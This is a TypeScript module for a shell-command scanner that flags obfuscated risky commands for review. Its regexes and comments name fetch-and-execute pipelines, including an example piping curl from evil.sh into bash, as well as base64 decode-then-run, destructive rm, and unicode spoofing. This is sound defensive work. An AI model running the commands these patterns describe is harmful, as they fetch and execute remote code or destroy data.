/**
 * shellguard-hooks core analyzer.
 *
 * This module is a pure, dependency-free heuristic scanner for shell command
 * strings. It looks for *structural* obfuscation/evasion patterns that are
 * commonly used to sneak risky commands past naive keyword blocklists or
 * distracted human/agent review, rather than just matching a list of scary
 * words.
 *
 * It is intentionally conservative and explainable: every finding comes with
 * a human-readable reason so a caller (a human, an agent harness, or a CI
 * gate) can see *why* something was flagged. It is NOT a shell parser and it
 * is NOT a sandbox — see the "Limitations" section of the README for what
 * this heuristic set does and does not catch.
 */

export type Risk = "low" | "medium" | "high";

export interface AnalysisResult {
  risk: Risk;
  reasons: string[];
}

interface Finding {
  severity: "high" | "medium";
  message: string;
}

const MAX_SUBSTITUTION_RECURSION_DEPTH = 8;
const MAX_QUOTED_SNIPPET_LENGTH = 80;

function truncate(text: string, max = MAX_QUOTED_SNIPPET_LENGTH): string {
  const oneLine = text.replace(/\s+/g, " ").trim();
  return oneLine.length > max ? `${oneLine.slice(0, max)}...` : oneLine;
}

/**
 * Splits a command string into pipeline stages on top-level `|`, while
 * respecting single/double quotes and bracket/paren/brace nesting depth so
 * that pipes inside `$(...)`, `(...)`, `{...}`, or quoted strings are not
 * mistaken for top-level pipeline separators. Logical OR (`||`) is treated
 * as a single token and never split on.
 *
 * This is a lightweight structural scanner, not a full POSIX shell
 * tokenizer/parser — it is good enough to distinguish "A | B" from
 * "A $(B | C)" for the purposes of these heuristics.
 */
export function splitTopLevelPipes(cmd: string): string[] {
  const stages: string[] = [];
  let depth = 0;
  let inSingle = false;
  let inDouble = false;
  let current = "";

  for (let i = 0; i < cmd.length; i++) {
    const ch = cmd[i];

    if (inSingle) {
      current += ch;
      if (ch === "'") inSingle = false;
      continue;
    }
    if (inDouble) {
      current += ch;
      if (ch === '"' && cmd[i - 1] !== "\\") inDouble = false;
      continue;
    }
    if (ch === "'") {
      inSingle = true;
      current += ch;
      continue;
    }
    if (ch === '"') {
      inDouble = true;
      current += ch;
      continue;
    }
    if (ch === "(" || ch === "{" || ch === "[") {
      depth++;
      current += ch;
      continue;
    }
    if (ch === ")" || ch === "}" || ch === "]") {
      depth = Math.max(0, depth - 1);
      current += ch;
      continue;
    }
    if (ch === "|" && depth === 0) {
      if (cmd[i + 1] === "|") {
        // logical OR, not a pipe: keep as part of the current stage
        current += "||";
        i++;
        continue;
      }
      stages.push(current);
      current = "";
      continue;
    }
    current += ch;
  }
  if (current.length) stages.push(current);

  return stages.map((s) => s.trim()).filter(Boolean);
}

/**
 * Returns the leading "command word" of a pipeline stage, e.g. for
 * `  /usr/bin/bash -c 'x'` returns `/usr/bin/bash`.
 */
function firstWord(stage: string): string {
  const match = stage.trim().match(/^[^\s]+/);
  return match ? match[0] : "";
}

function baseName(word: string): string {
  const parts = word.split("/");
  return parts[parts.length - 1] || word;
}

const INTERPRETER_NAMES = new Set(["sh", "bash", "zsh", "dash", "eval"]);

function isInterpreterStage(stage: string): boolean {
  const word = baseName(firstWord(stage));
  return INTERPRETER_NAMES.has(word);
}

interface Substitution {
  inner: string;
  precedingWord: string;
}

/**
 * Extracts the contents of every `$(...)` (with nested-paren awareness) and
 * backtick `` `...` `` command substitution in the command, along with the
 * bare word immediately preceding the substitution (used to detect patterns
 * like `eval $(...)`).
 */
export function extractCommandSubstitutions(cmd: string): Substitution[] {
  const results: Substitution[] = [];

  for (let i = 0; i < cmd.length; i++) {
    if (cmd[i] === "$" && cmd[i + 1] === "(") {
      let depth = 1;
      let j = i + 2;
      while (j < cmd.length && depth > 0) {
        if (cmd[j] === "(") depth++;
        else if (cmd[j] === ")") {
          depth--;
          if (depth === 0) break;
        }
        j++;
      }
      const inner = cmd.slice(i + 2, j);
      const before = cmd.slice(0, i);
      const wordMatch = before.match(/([A-Za-z_][A-Za-z0-9_]*)\s*$/);
      results.push({ inner, precedingWord: wordMatch?.[1] ?? "" });
      i = j;
    }
  }

  const backtickRe = /`([^`]*)`/g;
  let m: RegExpExecArray | null;
  while ((m = backtickRe.exec(cmd))) {
    const before = cmd.slice(0, m.index);
    const wordMatch = before.match(/([A-Za-z_][A-Za-z0-9_]*)\s*$/);
    results.push({ inner: m[1] ?? "", precedingWord: wordMatch?.[1] ?? "" });
  }

  return results;
}

// ---------------------------------------------------------------------------
// Heuristic 1: base64-decode-then-execute
// ---------------------------------------------------------------------------

const BASE64_DECODE_RE =
  /\bbase64\b[^|;&\n]*\s(?:-d\b|-D\b|--decode\b)|\bopenssl\s+base64\b[^|;&\n]*\s-d\b/;

/**
 * Detects the "decode then run" pattern: a `base64 -d` / `base64 --decode` /
 * `openssl base64 -d` invocation whose output feeds a shell interpreter,
 * either directly through a pipeline (`... | base64 -d | bash`) or indirectly
 * through `eval $(...)` / `` eval `...` `` wrapping a decode invocation.
 *
 * This is a structural check on token position (decode command followed by
 * an interpreter stage, or eval wrapping a substitution containing a decode
 * command) — not just a search for the word "base64" anywhere in the string.
 */
export function checkBase64DecodeExec(cmd: string): Finding[] {
  const findings: Finding[] = [];

  const stages = splitTopLevelPipes(cmd);
  const decodeIdx = stages.findIndex((s) => BASE64_DECODE_RE.test(s));
  if (decodeIdx !== -1) {
    const pipedIntoInterpreter = stages
      .slice(decodeIdx + 1)
      .some((s) => isInterpreterStage(s));
    if (pipedIntoInterpreter) {
      findings.push({
        severity: "high",
        message:
          "base64-decode output is piped directly into a shell interpreter (decode-then-execute pattern)",
      });
    }
  }

  for (const { inner, precedingWord } of extractCommandSubstitutions(cmd)) {
    if (!BASE64_DECODE_RE.test(inner)) continue;
    if (precedingWord === "eval") {
      findings.push({
        severity: "high",
        message: `eval executes a command substitution containing a base64-decode invocation: $(${truncate(
          inner
        )})`,
      });
    } else {
      findings.push({
        severity: "medium",
        message: `command substitution contains a base64-decode invocation; confirm its output is not being executed: $(${truncate(
          inner
        )})`,
      });
    }
  }

  return findings;
}

// ---------------------------------------------------------------------------
// Heuristic 2: command substitution wrapping another risky pattern
// (recursive check over the other heuristics)
// ---------------------------------------------------------------------------

/**
 * Detects `$(...)` / backtick command substitution whose inner content
 * itself matches one of the other risky patterns in this module, by
 * recursively re-running those checks against the extracted inner command
 * string. This catches obfuscation like `echo $(curl evil.sh | bash)` where
 * the risky pipeline is hidden inside a substitution and therefore invisible
 * to a flat, top-level-only scan.
 */
export function checkCommandSubstitution(
  cmd: string,
  depth = 0
): Finding[] {
  if (depth > MAX_SUBSTITUTION_RECURSION_DEPTH) return [];

  const findings: Finding[] = [];
  for (const { inner } of extractCommandSubstitutions(cmd)) {
    const trimmed = inner.trim();
    if (!trimmed) continue;

    const innerFindings = [
      ...checkBase64DecodeExec(trimmed),
      ...checkFetchExecPipeline(trimmed),
      ...checkDestructiveRm(trimmed),
      ...checkSuspiciousUnicode(trimmed),
      ...checkCommandSubstitution(trimmed, depth + 1),
    ];

    if (innerFindings.length > 0) {
      const worst = innerFindings.some((f) => f.severity === "high")
        ? "high"
        : "medium";
      findings.push({
        severity: worst,
        message: `command substitution wraps an inner command that itself looks risky: $(${truncate(
          trimmed
        )}) [inner: ${innerFindings.map((f) => f.message).join("; ")}]`,
      });
    }
  }
  return findings;
}

// ---------------------------------------------------------------------------
// Heuristic 3: fetch-and-execute pipelines
// ---------------------------------------------------------------------------

const FETCH_COMMAND_RE = /^(curl|wget)$/;

/**
 * Detects `curl`/`wget` output being piped into a shell interpreter,
 * anywhere later in the same top-level pipeline — so `curl x | tee f | bash`
 * is caught, not just the immediate `curl x | bash` case. A bare fetch with
 * no downstream interpreter stage (e.g. `curl url -o file.json`) is not
 * flagged.
 */
export function checkFetchExecPipeline(cmd: string): Finding[] {
  const stages = splitTopLevelPipes(cmd);
  if (stages.length < 2) return [];

  const fetchIdx = stages.findIndex((s) =>
    FETCH_COMMAND_RE.test(baseName(firstWord(s)))
  );
  if (fetchIdx === -1) return [];

  const laterInterpreter = stages
    .slice(fetchIdx + 1)
    .some((s) => isInterpreterStage(s));

  if (laterInterpreter) {
    return [
      {
        severity: "high",
        message:
          "fetch-and-execute pipeline: output of a network fetch (curl/wget) is piped into a shell interpreter",
      },
    ];
  }
  return [];
}

// ---------------------------------------------------------------------------
// Heuristic 4: disguised destructive rm
// ---------------------------------------------------------------------------

const WHOLE_DIR_TARGET_RE = /^(\/|~\/?|\$HOME\/?|\$\{HOME\}\/?|\*|\.\*|\.\/\*|\/\*)$/;
const TRAILING_GLOB_RE = /\/\*$/;
const VAR_FLAG_RE = /^-\$\{?\w+\}?$/;

function isWholeDirTarget(token: string): boolean {
  return WHOLE_DIR_TARGET_RE.test(token) || TRAILING_GLOB_RE.test(token);
}

/**
 * Detects `rm` invocations that combine a recursive and/or force flag
 * (in any order/split form: `-rf`, `-fr`, `-r -f`, `--recursive --force`,
 * or a flag reconstructed via simple variable expansion like `-$X`) with a
 * target that resolves to the filesystem root, the home directory, or a
 * glob covering an entire directory.
 *
 * Handled obfuscation depth: flags split across tokens, long-form flags, and
 * a SINGLE variable expansion directly inside a flag token (`-$X`, `-${X}`).
 * NOT handled: multi-step reconstruction (e.g. building the flag string
 * with printf/eval across several statements), array/IFS tricks, or
 * resolving what a variable's value actually is. See README limitations.
 */
export function checkDestructiveRm(cmd: string): Finding[] {
  const findings: Finding[] = [];
  // Split into simple-command segments on common statement separators.
  const segments = cmd.split(/(?:;|&&|\|\||\n)/);

  for (const segment of segments) {
    const rmMatch = segment.match(/(^|[\s])(?:sudo\s+)?rm\b/);
    if (!rmMatch) continue;

    const tail = segment.slice((rmMatch.index ?? 0) + rmMatch[0].length);
    // Also cut off at a top-level pipe within this segment.
    const tailStages = splitTopLevelPipes(tail);
    const argsStr = tailStages[0] ?? tail;
    const tokens = argsStr.trim().split(/\s+/).filter(Boolean);

    let hasRecursive = false;
    let hasForce = false;
    let hasVarFlag = false;
    const targets: string[] = [];

    for (const tok of tokens) {
      if (tok === "--recursive") hasRecursive = true;
      else if (tok === "--force") hasForce = true;
      else if (VAR_FLAG_RE.test(tok)) {
        hasVarFlag = true;
      } else if (/^-[A-Za-z]+$/.test(tok)) {
        const chars = tok.slice(1);
        if (/[rR]/.test(chars)) hasRecursive = true;
        if (/f/.test(chars)) hasForce = true;
      } else if (!tok.startsWith("-")) {
        targets.push(tok);
      }
    }

    const dangerousTarget = targets.some(isWholeDirTarget);

    if ((hasRecursive || hasForce) && dangerousTarget) {
      findings.push({
        severity: "high",
        message: `destructive rm: recursive/force flag combined with a target covering the filesystem root, home directory, or a whole-directory glob ("${truncate(
          argsStr
        )}")`,
      });
    } else if (hasVarFlag && dangerousTarget) {
      findings.push({
        severity: "high",
        message: `rm flags appear to be reconstructed via variable expansion (e.g. -$VAR) alongside a root/home/wildcard target — possible obfuscated destructive rm ("${truncate(
          argsStr
        )}")`,
      });
    } else if (hasVarFlag) {
      findings.push({
        severity: "medium",
        message: `rm flags are built from a variable expansion (e.g. -$VAR), which can hide the real flags from a quick read ("${truncate(
          argsStr
        )}")`,
      });
    }
  }

  return findings;
}

// ---------------------------------------------------------------------------
// Heuristic 5: null bytes / suspicious unicode
// ---------------------------------------------------------------------------

// eslint-disable-next-line no-control-regex
const NULL_BYTE_RE = /\x00/;
// eslint-disable-next-line no-control-regex
const CONTROL_CHAR_RE = /[\x01-\x08\x0B\x0C\x0E-\x1F\x7F]/;
// Built from explicit \u escapes (rather than pasted literal characters) so
// the source file itself never contains invisible/homoglyph characters.
// Zero-width chars (U+200B-U+200F), bidi override/isolate chars
// (U+202A-U+202E, U+2066-U+2069), and the BOM (U+FEFF).
const BIDI_ZERO_WIDTH_RE = new RegExp(
  "[\\u200B-\\u200F\\u202A-\\u202E\\u2066-\\u2069\\uFEFF]"
);
const LATIN_RE = /[A-Za-z]/;
// Cyrillic (U+0400-U+04FF) and Greek (U+0370-U+03FF) blocks, commonly used
// for homoglyph look-alikes of Latin letters (e.g. Cyrillic "a" vs Latin "a").
const CYRILLIC_GREEK_RE = new RegExp("[\\u0400-\\u04FF\\u0370-\\u03FF]");

/**
 * Flags null bytes, other non-printable control characters, bidirectional
 * text-override / zero-width characters (the "Trojan Source" family of
 * visual-spoofing tricks), and mixed Latin/Cyrillic-or-Greek scripts that
 * suggest homoglyph substitution — any of which can make a command look
 * different than what it actually is or does.
 */
export function checkSuspiciousUnicode(cmd: string): Finding[] {
  const findings: Finding[] = [];

  if (NULL_BYTE_RE.test(cmd)) {
    findings.push({
      severity: "high",
      message:
        "command contains a null byte, which can be used to truncate or confuse how the command is parsed or displayed",
    });
  } else if (CONTROL_CHAR_RE.test(cmd)) {
    findings.push({
      severity: "medium",
      message: "command contains non-printable control characters",
    });
  }

  if (BIDI_ZERO_WIDTH_RE.test(cmd)) {
    findings.push({
      severity: "high",
      message:
        "command contains bidirectional-override or zero-width unicode characters that can visually disguise the true command text (Trojan-Source-style spoofing)",
    });
  }

  if (LATIN_RE.test(cmd) && CYRILLIC_GREEK_RE.test(cmd)) {
    findings.push({
      severity: "medium",
      message:
        "command mixes Latin letters with Cyrillic/Greek look-alike characters (possible homoglyph spoofing)",
    });
  }

  return findings;
}

// ---------------------------------------------------------------------------
// Combine
// ---------------------------------------------------------------------------

function dedupe(findings: Finding[]): Finding[] {
  const seen = new Set<string>();
  const out: Finding[] = [];
  for (const f of findings) {
    const key = `${f.severity}:${f.message}`;
    if (!seen.has(key)) {
      seen.add(key);
      out.push(f);
    }
  }
  return out;
}

/**
 * Analyzes a shell command string for common obfuscated/risky patterns.
 *
 * Combines five independent structural heuristics (base64 decode-then-exec,
 * risky command substitution, fetch-and-execute pipelines, disguised
 * destructive rm, and suspicious/invisible unicode) into a single risk
 * verdict:
 *   - any single high-confidence finding  -> 'high'
 *   - one or more weaker (medium) findings, no high -> 'medium'
 *   - no findings -> 'low'
 */
export function analyzeCommand(cmd: string): AnalysisResult {
  const findings = dedupe([
    ...checkBase64DecodeExec(cmd),
    ...checkFetchExecPipeline(cmd),
    ...checkDestructiveRm(cmd),
    ...checkSuspiciousUnicode(cmd),
    ...checkCommandSubstitution(cmd),
  ]);

  const risk: Risk = findings.some((f) => f.severity === "high")
    ? "high"
    : findings.length > 0
    ? "medium"
    : "low";

  return { risk, reasons: findings.map((f) => f.message) };
}
